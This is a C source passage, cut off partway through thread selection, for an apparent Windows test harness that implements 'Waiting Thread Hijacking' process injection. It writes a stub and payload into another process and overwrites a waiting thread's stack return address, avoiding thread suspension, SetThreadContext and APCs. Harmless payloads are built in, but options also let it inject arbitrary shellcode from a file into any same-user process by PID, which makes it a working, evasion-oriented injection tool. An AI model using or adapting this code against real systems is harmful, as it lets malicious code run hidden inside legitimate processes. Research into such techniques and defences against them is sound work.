/*
 * Technique 6: Waiting Thread Hijacking (WTH)
 *
 *   OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
 *               PROCESS_QUERY_INFORMATION | SYNCHRONIZE)
 *   NtQuerySystemInformation(SystemProcessInformation)
 *     -> find a thread in Waiting state with wait reason WrQueue
 *   OpenThread(THREAD_GET_CONTEXT) -> GetThreadContext
 *     -> ReadProcessMemory([RSP]) to read the syscall wrapper's return address
 *     -> validate return target lies in ntdll/kernel32/kernelbase
 *   VirtualAllocEx + WriteProcessMemory (register/flag-saving stub + payload)
 *   WriteProcessMemory(stack return slot, stub_entry)  // no suspend / no APC
 *   wait for the waiting thread to wake naturally, execute the payload, and
 *   let the stub restore GPRs/RFLAGS and jump back to the original return.
 *
 * No SuspendThread/ResumeThread, SetThreadContext, or APC APIs are used.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for payload execution / verification (default 5000)
 *   --thread-id <tid>     target a specific (waiting) thread
 *   --wait-reason <name>  queue (default, WrQueue only) | any
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: queue
 *   --rwx                 allocate PAGE_EXECUTE_READWRITE (default: RW -> RX)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: run victim for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdarg.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define RESTORE_SETTLE_MS       250

/* Stub blob layout. Offset 0 holds the original return address, code starts at
 * offset 16 (16-byte aligned), and the payload follows the code. The completion
 * marker lives in a separate RW allocation so the blob can be RX by default. */
#define WTH_RET_SLOT_OFF 0x00
#define WTH_CODE_OFF     0x10
#define WTH_MARKER       0x36485457UL /* "WTH6" */

#define THREAD_STATE_WAITING 5
#define WAIT_REASON_WRQUEUE  15

#define EVENT_WAKE_FMT L"Local\\procinj-wth-wake-%lu"

#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_BUFFER_TOO_SMALL
#define STATUS_BUFFER_TOO_SMALL ((NTSTATUS)0xC0000023L)
#endif

typedef NTSTATUS (NTAPI *pNtQuerySystemInformation)(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength);

typedef HRESULT (WINAPI *pSetThreadDescription)(HANDLE hThread, PCWSTR lpThreadDescription);

#define SystemProcessInformationClass 5

typedef struct {
    LARGE_INTEGER KernelTime;
    LARGE_INTEGER UserTime;
    LARGE_INTEGER CreateTime;
    ULONG         WaitTime;
    ULONG         Pad0;
    PVOID         StartAddress;
    CLIENT_ID     ClientId;
    LONG          Priority;
    LONG          BasePriority;
    ULONG         ContextSwitches;
    ULONG         ThreadState;
    ULONG         WaitReason;
    ULONG         Pad1;
} SYSTEM_THREAD_INFORMATION_X64;

typedef struct {
    ULONG       NextEntryOffset;
    ULONG       NumberOfThreads;
    LARGE_INTEGER WorkingSetPrivateSize;
    ULONG       HardFaultCount;
    ULONG       NumberOfThreadsHighWatermark;
    ULONGLONG   CycleTime;
    LARGE_INTEGER CreateTime;
    LARGE_INTEGER UserTime;
    LARGE_INTEGER KernelTime;
    UNICODE_STRING ImageName;
    LONG        BasePriority;
    ULONG       Pad0;
    HANDLE      UniqueProcessId;
    HANDLE      InheritedFromUniqueProcessId;
    ULONG       HandleCount;
    ULONG       SessionId;
    ULONG_PTR   UniqueProcessKey;
    SIZE_T      PeakVirtualSize;
    SIZE_T      VirtualSize;
    ULONG       PageFaultCount;
    ULONG       Pad1;
    SIZE_T      PeakWorkingSetSize;
    SIZE_T      WorkingSetSize;
    SIZE_T      QuotaPeakPagedPoolUsage;
    SIZE_T      QuotaPagedPoolUsage;
    SIZE_T      QuotaPeakNonPagedPoolUsage;
    SIZE_T      QuotaNonPagedPoolUsage;
    SIZE_T      PagefileUsage;
    SIZE_T      PeakPagefileUsage;
    SIZE_T      PrivatePageCount;
    LARGE_INTEGER ReadOperationCount;
    LARGE_INTEGER WriteOperationCount;
    LARGE_INTEGER OtherOperationCount;
    LARGE_INTEGER ReadTransferCount;
    LARGE_INTEGER WriteTransferCount;
    LARGE_INTEGER OtherTransferCount;
    SYSTEM_THREAD_INFORMATION_X64 Threads[1];
} SYSTEM_PROCESS_INFORMATION_X64;

_Static_assert(offsetof(SYSTEM_PROCESS_INFORMATION_X64, Threads) == 0x100,
               "SYSTEM_PROCESS_INFORMATION x64 layout mismatch");
_Static_assert(sizeof(SYSTEM_THREAD_INFORMATION_X64) == 0x50,
               "SYSTEM_THREAD_INFORMATION x64 layout mismatch");

typedef enum {
    VICTIM_MODE_QUEUE = 0
} VictimMode;

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

typedef struct {
    WCHAR    name[64];
    ULONGLONG base;
    DWORD    size;
} ModuleInfo;

typedef struct {
    ModuleInfo *items;
    int         count;
    int         cap;
} ModuleList;

typedef struct {
    DWORD      tid;
    DWORD      wait_reason;
    DWORD      thread_state;
    ULONGLONG  start_address;
    ULONGLONG  rsp;
    ULONGLONG  ret;
    ULONGLONG  ret_module_base;
    WCHAR      ret_module_name[64];
    ULONGLONG  ret_module_offset;
    HANDLE     h_thread;
} WaitCandidate;

typedef struct {
    HANDLE iocp;
    HANDLE stop_event;
} VictimCtx;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";
static pNtQuerySystemInformation g_pNtQuerySystemInformation = NULL;
static pSetThreadDescription g_pSetThreadDescription = NULL;

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--thread-id TID] [--wait-reason queue|any]\n"
        "       %*s [--victim-mode queue] [--rwx] [--keep-victim]\n"
        "\n"
        "mechanism:\n"
        "  overwrites the stack return address of a thread blocked in a syscall wait\n"
        "  so that when the wait returns the thread enters a stub that saves GPRs and\n"
        "  RFLAGS, runs the payload, restores them, and jumps back to the original\n"
        "  return target. No SuspendThread/ResumeThread, SetThreadContext, or APC is\n"
        "  used; the thread handle is opened with THREAD_GET_CONTEXT only.\n"
        "preconditions:\n"
        "  target needs a same-user running x64 process; access rights:\n"
        "  PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |\n"
        "  PROCESS_QUERY_INFORMATION | SYNCHRONIZE. The target must already have a\n"
        "  waiting thread (default: ThreadState=Waiting, WaitReason=WrQueue, e.g.\n"
        "  GetQueuedCompletionStatus/NtRemoveIoCompletion or a thread-pool worker in\n"
        "  NtWaitForWorkViaWorkerFactory) whose [RSP] return address lies inside\n"
        "  ntdll.dll, kernel32.dll, or kernelbase.dll. The thread must eventually\n"
        "  return from its wait on its own so the overwritten return address executes;\n"
        "  otherwise the injector times out and restores the original return address.\n"
        "lab victim (test harness only, not a generic real target):\n"
        "  --victim-mode queue creates a worker thread blocked in\n"
        "  GetQueuedCompletionStatus (WrQueue wait in NtRemoveIoCompletion) plus a\n"
        "  named wake event Local\\procinj-wth-wake-<pid>; the injector signals that\n"
        "  event after patching the stack. The victim thread and event exist only to\n"
        "  provide a deterministic lab precondition.\n"
        "real target selection:\n"
        "  --pid PID [--thread-id TID] [--wait-reason queue|any]. Without --thread-id\n"
        "  the injector enumerates SystemProcessInformation and probes candidates,\n"
        "  rejecting threads outside Waiting/WrQueue (default) or whose [RSP] return\n"
        "  target is not inside ntdll/kernel32/kernelbase. Use --thread-id for a known\n"
        "  idle/waiting thread; verifiable payloads fail on --timeout if the target\n"
        "  does not wake or the precondition is missing.\n"
        "cleanup:\n"
        "  if the payload returns, the stub writes a completion marker, restores GPRs\n"
        "  and RFLAGS, and jumps to the original return address; the injector waits a\n"
        "  short settle window and frees its remote allocation. On timeout it writes\n"
        "  the original return address back to the stack and leaves the remote buffer\n"
        "  in place for a live external target. Spawned victims are terminated unless\n"
        "  --keep-victim is given.\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

static void wide_to_narrow(const WCHAR *w, char *out, size_t out_size)
{
    if (!w || !out || out_size == 0) {
        return;
    }
    if (WideCharToMultiByte(CP_ACP, 0, w, -1, out, (int)out_size, NULL, NULL) == 0) {
        out[0] = '\0';
    }
    out[out_size - 1] = '\0';
}

static const char *wait_reason_name(DWORD reason)
{
    switch (reason) {
    case 0:  return "Executive";
    case 1:  return "FreePage";
    case 2:  return "PageIn";
    case 3:  return "PoolAllocation";
    case 4:  return "DelayExecution";
    case 5:  return "Suspended";
    case 6:  return "UserRequest";
    case 13: return "WrUserRequest";
    case 14: return "WrEventPair";
    case 15: return "WrQueue";
    case 16: return "WrLpcReceive";
    case 17: return "WrLpcReply";
    case 18: return "WrVirtualMemory";
    case 19: return "WrPageOut";
    case 20: return "WrRendezvous";
    case 21: return "WrKeyedEvent";
    case 22: return "WrTerminated";
    case 23: return "WrProcessInSwap";
    case 26: return "WrKernel";
    case 27: return "WrResource";
    case 28: return "WrPushLock";
    case 29: return "WrMutex";
    default: return "Other";
    }
}

static const char *thread_state_name(DWORD state)
{
    switch (state) {
    case 0: return "Initialized";
    case 1: return "Ready";
    case 2: return "Running";
    case 3: return "Standby";
    case 4: return "Terminated";
    case 5: return "Waiting";
    case 6: return "Transition";
    case 7: return "DeferredReady";
    default: return "Unknown";
    }
}

static void load_dynamic_apis(void)
{
    HMODULE h_ntdll = GetModuleHandleW(L"ntdll.dll");
    HMODULE h_k32   = GetModuleHandleW(L"kernel32.dll");

    if (h_ntdll) {
        g_pNtQuerySystemInformation =
            (pNtQuerySystemInformation)(void *)GetProcAddress(h_ntdll, "NtQuerySystemInformation");
    }
    if (h_k32 && !g_pSetThreadDescription) {
        g_pSetThreadDescription =
            (pSetThreadDescription)(void *)GetProcAddress(h_k32, "SetThreadDescription");
    }
}

/* Duplicate a standard handle so it can be inherited by the victim process.
 * This lets injected shellcode that writes to STD_OUTPUT_HANDLE appear in our
 * own captured stdout. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static const WCHAR *victim_mode_name(VictimMode mode)
{
    (void)mode;
    return L"queue";
}

static BOOL spawn_victim(DWORD wait_ms, VictimMode victim_mode, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 192];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-wait %lu --victim-mode %ls",
             exe, (unsigned long)wait_ms, victim_mode_name(victim_mode));

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static DWORD WINAPI victim_iocp_worker(LPVOID param)
{
    VictimCtx *ctx = (VictimCtx *)param;
    for (;;) {
        DWORD bytes = 0;
        ULONG_PTR key = 0;
        LPOVERLAPPED ov = NULL;
        BOOL ok = GetQueuedCompletionStatus(ctx->iocp, &bytes, &key, &ov, INFINITE);
        (void)ok;
        if (WaitForSingleObject(ctx->stop_event, 0) == WAIT_OBJECT_0) {
            break;
        }
    }
    return 0;
}

static int run_victim(DWORD wait_ms, VictimMode mode)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)wait_ms;
    WCHAR event_name[128];
    HANDLE iocp = NULL;
    HANDLE stop_event = NULL;
    HANDLE wake_event = NULL;
    HANDLE worker = NULL;
    DWORD worker_tid = 0;
    VictimCtx ctx;
    OVERLAPPED dummy;
    HANDLE waits[2];
    int rc = 0;

    (void)mode;

    ZeroMemory(&dummy, sizeof(dummy));
    iocp = CreateIoCompletionPort(INVALID_HANDLE_VALUE, NULL, 0, 1);
    stop_event = CreateEventW(NULL, TRUE, FALSE, NULL);
    swprintf(event_name, sizeof(event_name) / sizeof(event_name[0]),
             EVENT_WAKE_FMT, (unsigned long)GetCurrentProcessId());
    wake_event = CreateEventW(NULL, FALSE, FALSE, event_name);
    if (!iocp || !stop_event || !wake_event) {
        fprintf(stderr, "[-] victim init failed (iocp error %lu, event error %lu)\n",
                GetLastError(), GetLastError());
        rc = 1;
        goto cleanup;
    }

    ctx.iocp = iocp;
    ctx.stop_event = stop_event;
    worker = CreateThread(NULL, 0, victim_iocp_worker, &ctx, 0, &worker_tid);
    if (!worker) {
        fprintf(stderr, "[-] victim CreateThread failed (error %lu)\n", GetLastError());
        rc = 1;
        goto cleanup;
    }
    if (g_pSetThreadDescription) {
        g_pSetThreadDescription(worker, L"procinj-wth-worker");
    }

    waits[0] = stop_event;
    waits[1] = wake_event;

    /* The worker blocks in GetQueuedCompletionStatus -> NtRemoveIoCompletion
     * (WaitReason WrQueue). The concurrency event is manual-reset and wakes the
     * worker once when the injector signals it. On expiry, cleanup wakes the
     * worker with a final queued completion after setting stop_event. */
    while (GetTickCount64() < deadline) {
        ULONGLONG now = GetTickCount64();
        ULONGLONG left;
        DWORD slice;
        DWORD w;

        if (now >= deadline) {
            break;
        }
        left = deadline - now;
        slice = left > 50 ? 50 : (DWORD)left;
        w = WaitForMultipleObjects(2, waits, FALSE, slice);
        if (w == WAIT_OBJECT_0) {
            break;
        }
        if (w == WAIT_OBJECT_0 + 1) {
            PostQueuedCompletionStatus(iocp, 0, 0x575448, &dummy);
        }
    }

cleanup:
    if (stop_event) {
        SetEvent(stop_event);
    }
    if (iocp) {
        PostQueuedCompletionStatus(iocp, 0, 0x575448, &dummy);
    }
    if (worker) {
        WaitForSingleObject(worker, 1000);
        CloseHandle(worker);
    }
    if (wake_event) CloseHandle(wake_event);
    if (stop_event) CloseHandle(stop_event);
    if (iocp)       CloseHandle(iocp);
    return rc;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static NTSTATUS query_system_processes(BYTE **buf_out, ULONG *size_out)
{
    ULONG size = 256 * 1024;
    int attempt;

    *buf_out = NULL;
    *size_out = 0;
    if (!g_pNtQuerySystemInformation) {
        return (NTSTATUS)0xC0000002L;
    }

    for (attempt = 0; attempt < 12; attempt++) {
        BYTE *buf;
        ULONG needed = 0;
        NTSTATUS status;

        buf = (BYTE *)malloc(size);
        if (!buf) {
            return (NTSTATUS)0xC0000017L;
        }
        status = g_pNtQuerySystemInformation(SystemProcessInformationClass,
                                             buf, size, &needed);
        if (status == 0) {
            *buf_out = buf;
            *size_out = size;
            return status;
        }
        free(buf);
        if (status == STATUS_INFO_LENGTH_MISMATCH ||
            status == STATUS_BUFFER_TOO_SMALL) {
            ULONG next = needed > size ? needed : size * 2;
            if (next <= size) {
                next = size * 2;
            }
            size = next + 64 * 1024;
            continue;
        }
        return status;
    }
    return STATUS_INFO_LENGTH_MISMATCH;
}

static void free_module_list(ModuleList *ml)
{
    free(ml->items);
    ZeroMemory(ml, sizeof(*ml));
}

static BOOL load_target_modules(DWORD pid, ModuleList *ml)
{
    HANDLE snap;
    MODULEENTRY32W me;
    BOOL more;

    ZeroMemory(ml, sizeof(*ml));
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[-] module snapshot for pid %lu failed (error %lu)\n",
                (unsigned long)pid, GetLastError());
        return FALSE;
    }

    ZeroMemory(&me, sizeof(me));
    me.dwSize = sizeof(me);
    more = Module32FirstW(snap, &me);
    while (more) {
        if (ml->count == ml->cap) {
            int new_cap = ml->cap == 0 ? 64 : ml->cap * 2;
            ModuleInfo *new_items = (ModuleInfo *)realloc(
                ml->items, (size_t)new_cap * sizeof(ModuleInfo));
            if (!new_items) {
                CloseHandle(snap);
                free_module_list(ml);
                return FALSE;
            }
            ml->items = new_items;
            ml->cap = new_cap;
        }
        ZeroMemory(&ml->items[ml->count], sizeof(ModuleInfo));
        wcsncpy(ml->items[ml->count].name, me.szModule,
                sizeof(ml->items[ml->count].name) / sizeof(WCHAR) - 1);
        ml->items[ml->count].base = (ULONGLONG)(ULONG_PTR)me.modBaseAddr;
        ml->items[ml->count].size = me.modBaseSize;
        ml->count++;
        more = Module32NextW(snap, &me);
    }
    CloseHandle(snap);
    return ml->count > 0;
}

static BOOL module_is_allowed(const WCHAR *name)
{
    return _wcsicmp(name, L"ntdll.dll") == 0 ||
           _wcsicmp(name, L"kernel32.dll") == 0 ||
           _wcsicmp(name, L"kernelbase.dll") == 0;
}

static BOOL find_module_for_address(const ModuleList *ml, ULONGLONG addr,
                                    const ModuleInfo **out_mod, ULONGLONG *offset_out)
{
    int i;
    for (i = 0; i < ml->count; i++) {
        ULONGLONG base = ml->items[i].base;
        ULONGLONG end = base + (ULONGLONG)ml->items[i].size;
        if (addr >= base && addr < end) {
            if (out_mod) {
                *out_mod = &ml->items[i];
            }
            if (offset_out) {
                *offset_out = addr - base;
            }
            return TRUE;
        }
    }
    return FALSE;
}

static void set_error(char *buf, size_t buf_size, const char *fmt, ...)
{
    va_list ap;
    if (!buf || buf_size == 0) {
        return;
    }
    va_start(ap, fmt);
    vsnprintf(buf, buf_size, fmt, ap);
    va_end(ap);
    buf[buf_size - 1] = '\0';
}

/* SYSTEM_PROCESS_INFORMATION places PeakWorkingSetSize as SIZE_T on current
 * Windows 11 builds (threads at +0x100) but as ULONG on older builds (threads
 * at +0xF8). Detect the layout from the target process entry's thread records
 * and validate every ClientId/ThreadState/WaitReason before using it. */
static size_t detect_threads_offset(const BYTE *entry, size_t entry_size,
                                    DWORD pid, ULONG thread_count)
{
    static const size_t candidates[] = { 0x100, 0xF8 };
    size_t c;

    if (thread_count == 0 || thread_count > 4096) {
        return 0;
    }
    for (c = 0; c < sizeof(candidates) / sizeof(candidates[0]); c++) {
        size_t threads_off = candidates[c];
        ULONG i;
        BOOL ok = TRUE;

        if (threads_off + (size_t)thread_count * sizeof(SYSTEM_THREAD_INFORMATION_X64) >
            entry_size) {
            continue;
        }
        for (i = 0; i < thread_count; i++) {
            const SYSTEM_THREAD_INFORMATION_X64 *ti =
                (const SYSTEM_THREAD_INFORMATION_X64 *)(entry + threads_off +
                    (size_t)i * sizeof(SYSTEM_THREAD_INFORMATION_X64));
            if ((DWORD)(ULONG_PTR)ti->ClientId.UniqueProcess != pid ||
                ti->ThreadState > 10 || ti->WaitReason > 64) {
                ok = FALSE;
                break;
            }
        }
        if (ok) {
            return threads_off;
        }
    }
    return 0;
}

static BOOL probe_candidate(HANDLE h_proc, const ModuleList *modules,
                            DWORD pid, DWORD tid, DWORD state, DWORD reason,
                            ULONGLONG start_addr, WaitCandidate *out,
                            char *error, size_t error_size)
{
    HANDLE h_thread;
    CONTEXT ctx;
    ULONGLONG orig_ret = 0;
    SIZE_T rd = 0;
    const ModuleInfo *mod = NULL;
    ULONGLONG mod_off = 0;

    (void)pid;
    ZeroMemory(out, sizeof(*out));

    h_thread = OpenThread(THREAD_GET_CONTEXT, FALSE, tid);
    if (!h_thread) {
        set_error(error, error_size,
                  "tid=%lu OpenThread(THREAD_GET_CONTEXT) failed (error %lu)",
                  (unsigned long)tid, GetLastError());
        return FALSE;
    }

    ZeroMemory(&ctx, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_CONTROL;
    if (!GetThreadContext(h_thread, &ctx)) {
        DWORD err = GetLastError();
        ZeroMemory(&ctx, sizeof(ctx));
        ctx.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(h_thread, &ctx)) {
            set_error(error, error_size,
                      "tid=%lu GetThreadContext failed (error %lu, fallback %lu)",
                      (unsigned long)tid, (unsigned long)err, GetLastError());
            CloseHandle(h_thread);
            return FALSE;
        }
    }

    if (ctx.Rsp < 0x10000ULL || ctx.Rsp >= 0x0000800000000000ULL ||
        (ctx.Rsp & 7ULL) != 0) {
        set_error(error, error_size,
                  "tid=%lu invalid waiting RSP 0x%p", (unsigned long)tid,
                  (void *)(ULONG_PTR)ctx.Rsp);
        CloseHandle(h_thread);
        return FALSE;
    }

    if (!ReadProcessMemory(h_proc, (LPCVOID)(ULONG_PTR)ctx.Rsp,
                           &orig_ret, sizeof(orig_ret), &rd) ||
        rd != sizeof(orig_ret)) {
        set_error(error, error_size,
                  "tid=%lu ReadProcessMemory([RSP=0x%p]) failed (error %lu)",
                  (unsigned long)tid, (void *)(ULONG_PTR)ctx.Rsp, GetLastError());
        CloseHandle(h_thread);
        return FALSE;
    }

    if (!find_module_for_address(modules, orig_ret, &mod, &mod_off)) {
        set_error(error, error_size,
                  "tid=%lu [RSP]=0x%p -> ret 0x%llx not inside any loaded module",
                  (unsigned long)tid, (void *)(ULONG_PTR)ctx.Rsp,
                  (unsigned long long)orig_ret);
        CloseHandle(h_thread);
        return FALSE;
    }
    if (!module_is_allowed(mod->name)) {
        char mod_name[128];
        wide_to_narrow(mod->name, mod_name, sizeof(mod_name));
        set_error(error, error_size,
                  "tid=%lu ret 0x%llx in %s+0x%llx (must be ntdll/kernel32/kernelbase)",
                  (unsigned long)tid, (unsigned long long)orig_ret, mod_name,
                  (unsigned long long)mod_off);
        CloseHandle(h_thread);
        return FALSE;
    }

    out->tid = tid;
    out->wait_reason = reason;
    out->thread_state = state;
    out->start_address = start_addr;
    out->rsp = (ULONGLONG)ctx.Rsp;
    out->ret = orig_ret;
    out->ret_module_base = mod->base;
    out->ret_module_offset = mod_off;
    wcsncpy(out->ret_module_name, mod->name,
            sizeof(out->ret_module_name) / sizeof(WCHAR) - 1);
    out->h_thread = h_thread;
    return TRUE;
}

static BOOL select_waiting_thread(DWORD pid, HANDLE h_proc,
                                  const ModuleList *modules,
                                  DWORD only_tid, int any_reason,
                                  DWORD window_ms, WaitCandidate *out,
                                  char *last_error, size_t last_error_size)
{
    ULONGLONG deadline = GetTickCount64() + (ULONGLONG)window_ms;

    ZeroMemory(out, sizeof(*out));
    if (last_error && last_error_size) {
        last_error[0] = '\0';
    }

    int pass;
    for (pass = 0;; pass++) {
        BYTE *buf = NULL;
        ULONG buf_size = 0;
        NTSTATUS status = query_system_processes(&buf, &buf_size);
        int found_pid = 0;
        int found_tid = 0;
        BOOL selected = FALSE;
        WaitCandidate fallback;
        int have_fallback = 0;

        ZeroMemory(&fallback, sizeof(fallback));

        if (!buf) {
            char err[256];
            set_error(err, sizeof(err),
                      "NtQuerySystemInformation(SystemProcessInformation) failed (status 0x%lx)",
                      (unsigned long)status);
            if (last_error && last_error_size) {
                snprintf(last_error, last_error_size, "%s", err);
            }
        } else {
            size_t off = 0;
            while (off + offsetof(SYSTEM_PROCESS_INFORMATION_X64, UniqueProcessId) + sizeof(HANDLE) <= buf_size) {
                SYSTEM_PROCESS_INFORMATION_X64 *pi =
                    (SYSTEM_PROCESS_INFORMATION_X64 *)(buf + off);
                ULONG i;

                if ((DWORD)(ULONG_PTR)pi->UniqueProcessId == pid) {
                    size_t entry_size = pi->NextEntryOffset ?
                        (size_t)pi->NextEntryOffset : (buf_size - off);
                    size_t threads_off;

                    found_pid = 1;
                    threads_off = detect_threads_offset(buf + off, entry_size, pid,
                                                        pi->NumberOfThreads);
                    if (threads_off == 0) {
                        if (last_error && last_error_size) {
                            set_error(last_error, last_error_size,
                                      "unsupported SYSTEM_PROCESS_INFORMATION thread layout "
                                      "for pid %lu (%lu threads)",
                                      (unsigned long)pid,
                                      (unsigned long)pi->NumberOfThreads);
                        }
                        i = pi->NumberOfThreads;
                    }
                    for (i = 0; threads_off != 0 && i < pi->NumberOfThreads; i++) {
                        size_t t_off = off + threads_off +
                            (size_t)i * sizeof(SYSTEM_THREAD_INFORMATION_X64);
                        SYSTEM_THREAD_INFORMATION_X64 *ti;
                        DWORD tid;
                        char probe_err[256];
                        BOOL wait_ok;

                        if (t_off + sizeof(SYSTEM_THREAD_INFORMATION_X64) > buf_size) {
                            break;
                        }
                        ti = (SYSTEM_THREAD_INFORMATION_X64 *)(buf + t_off);
                        tid = (DWORD)(ULONG_PTR)ti->ClientId.UniqueThread;
                        if (only_tid != 0 && tid != only_tid) {
                            continue;
                        }
                        if (only_tid != 0) {
                            found_tid = 1;
                        }
                        if (pass == 0) {
                            printf("[*] thread candidate: tid=%lu state=%lu/%s "
                                   "wait_reason=%lu/%s\n",
                                   (unsigned long)tid, (unsigned long)ti->ThreadState,
                                   thread_state_name(ti->ThreadState),
                                   (unsigned long)ti->WaitReason,
                                   wait_reason_name(ti->WaitReason));
                        }

                        if (ti->ThreadState != THREAD_STATE_WAITING) {
                            if (only_tid != 0 && last_error && last_error_size) {
                                set_error(last_error, last_error_size,
                                          "tid=%lu is not waiting (state=%lu/%s, wait reason=%lu/%s)",
                                          (unsigned long)tid,
                                          (unsigned long)ti->ThreadState,
                                          thread_state_name(ti->ThreadState),
                                          (unsigned long)ti->WaitReason,
                                          wait_reason_name(ti->WaitReason));
                            }
                            continue;
                        }
                        wait_ok = any_reason || ti->WaitReason == WAIT_REASON_WRQUEUE;
                        if (!wait_ok) {
                            if (only_tid != 0 && last_error && last_error_size) {
                                set_error(last_error, last_error_size,
                                          "tid=%lu waiting with reason %lu/%s, not WrQueue "
                                          "(use --wait-reason any to allow it)",
                                          (unsigned long)tid,
                                          (unsigned long)ti->WaitReason,
                                          wait_reason_name(ti->WaitReason));
                            }
                            continue;
                        }

                        probe_err[0] = '\0';
                        {
                            WaitCandidate probe;
                            if (probe_candidate(h_proc, modules, pid, tid,
                                                ti->ThreadState, ti->WaitReason,
                                                (ULONGLONG)(ULONG_PTR)ti->StartAddress,
                                                &probe, probe_err, sizeof(probe_err))) {
                                /* Prefer a syscall wrapper caller in kernelbase/kernel32
                                 * (e.g. NtRemoveIoCompletion via GetQueuedCompletionStatus)
                                 * over ntdll thread-pool workers (TppWorkerThread) when
                                 * both are present. Keep an ntdll candidate as fallback. */
                                if (_wcsicmp(probe.ret_module_name, L"ntdll.dll") != 0) {
                                    if (have_fallback) {
                                        CloseHandle(fallback.h_thread);
                                        have_fallback = 0;
                                    }
                                    *out = probe;
                                    selected = TRUE;
                                    break;
                                }
                                if (!have_fallback) {
                                    fallback = probe;
                                    have_fallback = 1;
                                } else {
                                    CloseHandle(probe.h_thread);
                                }
                                continue;
                            }
                        }
                        if (probe_err[0] != '\0') {
                            if (pass == 0) {
                                printf("[*] probe rejected: %s\n", probe_err);
                            }
                            if (last_error && last_error_size) {
                                snprintf(last_error, last_error_size, "%s", probe_err);
                            }
                        }
                    }
                }
                if (selected) {
                    break;
                }
                if (pi->NextEntryOffset == 0) {
                    break;
                }
                off += pi->NextEntryOffset;
                if (off >= buf_size) {
                    break;
                }
            }

            if (!selected && have_fallback) {
                *out = fallback;
                have_fallback = 0;
                selected = TRUE;
            }
            if (!selected && last_error && last_error_size) {
                if (!found_pid) {
                    set_error(last_error, last_error_size,
                              "process pid %lu not found in SystemProcessInformation",
                              (unsigned long)pid);
                } else if (only_tid != 0 && !found_tid) {
